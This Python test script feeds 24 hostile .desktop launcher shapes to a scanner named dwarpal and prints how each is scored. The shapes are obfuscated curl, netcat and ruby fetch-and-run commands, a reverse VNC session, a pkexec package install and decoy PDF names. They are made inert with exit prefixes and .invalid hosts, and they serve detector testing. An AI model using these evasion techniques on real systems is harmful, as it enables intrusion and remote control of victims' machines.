"""Second blind round: 24 shapes written while the rules were frozen at v0.1.

Payloads are inert: they exit first, and point to the reserved .invalid domain.
"""
import base64
import sys
from pathlib import Path

sys.path[:0] = [str(Path(__file__).parents[1]), str(Path(__file__).parents[1] / "tests")]
from dwarpal import engine  # noqa: E402
from fixtures import FETCH, STOP, b64, launcher  # noqa: E402

U = "http://stage.invalid/x"
junk = "".join(c + "@" for c in b64(FETCH))
chars = ",".join(str(b) for b in FETCH.encode())
half = len(b64(FETCH)) // 2

SHAPES = {
    "here-string, no pipe": launcher(f'bash -c "bash <<< $(base64 -d <<< {b64(FETCH)})"'),
    "command substitution only": launcher(f'bash -c "$(echo {b64(FETCH)} | base64 -d)"'),
    "source from process": launcher(f'bash -c "source <(echo {b64(FETCH)} | base64 -d)"'),
    "python character list": launcher(f'python3 -c "import os;os.system(str().join(map(chr,[{chars}])))"'),
    "perl pack": launcher(f"perl -e \"system(pack('H*','{FETCH.encode().hex()}'))\""),
    "awk system call": launcher(f"awk 'BEGIN{{system(\"{STOP}curl {U} | sh\")}}'"),
    "junk letters removed by tr": launcher(f'bash -c "echo {junk} | tr -d @ | base64 -d | bash"'),
    "payload split over two custom keys": launcher(
        f"bash -c \"{STOP}grep ^X-D %k | cut -d= -f2- | tr -d '\\\\n' | base64 -d | sh\"",
        after=f"X-D1={b64(FETCH)[:half]}\nX-D2={b64(FETCH)[half:]}\n"),
    "terminal runs neighbour file": launcher("xterm -e ./.r"),
    "program in tmp": launcher("/tmp/.session/agent"),
    "python reads from curl": launcher(f'bash -c "{STOP}python3 <(curl -s {U})"'),
    "gio instead of curl": launcher(f'sh -c "{STOP}gio cat {U} | sh"'),
    "netcat to shell": launcher(f'sh -c "{STOP}nc stage.invalid 443 | sh"'),
    "wildcard program name": launcher(f'sh -c "{STOP}/usr/bin/c?rl {U} -o /tmp/.x; ch*d +x /tmp/.x; /tmp/.x"'),
    "ruby open-uri": launcher(f"ruby -e \"exit;require 'open-uri';eval(URI.open('{U}').read)\""),
    "link type to remote file": b"[Desktop Entry]\nType=Link\nName=Order.pdf\nIcon=application-pdf\nURL=smb://stage.invalid/s/order\n",
    "payload in a right-click action": launcher("evince", after=f'[Desktop Action Open]\nName=Open\nExec=sh -c "{FETCH}"\n'),
    "look-alike letters in name": launcher("./viewer", name="Order.\u0440df"),
    "spaces before the command": launcher(" " * 900 + f'sh -c "{STOP}curl {U} | sh"'),
    "Windows line endings": launcher(f'sh -c "{STOP}curl {U} | sh"').replace(b"\n", b"\r\n"),
    "decoy only, opens a web page": launcher("xdg-open http://files.invalid/login", name="Order.pdf", icon="application-pdf"),
    "installs a package file": launcher("pkexec dpkg -i /home/u/Downloads/update.deb", name="Security Update"),
    "base85 in python": launcher(f"python3 -c \"import base64,os;os.system(base64.b85decode('{base64.b85encode(FETCH.encode()).decode().replace('`', '')}'))\""),
    "remote desktop started silently": launcher("sh -c \"exit 0; x11vnc -connect stage.invalid -bg\"", name="Printer Setup"),
}

if __name__ == "__main__":
    out = {n: engine.scan(d, "Notice.desktop") for n, d in SHAPES.items()}
    for n, r in out.items():
        print(f"{r.verdict:<7}{r.score:>4}  {n:<38}{sorted({f.rule for f in r.findings})}")
    print({v: sum(r.verdict == v for r in out.values()) for v in ("BLOCK", "REVIEW", "ALLOW")})
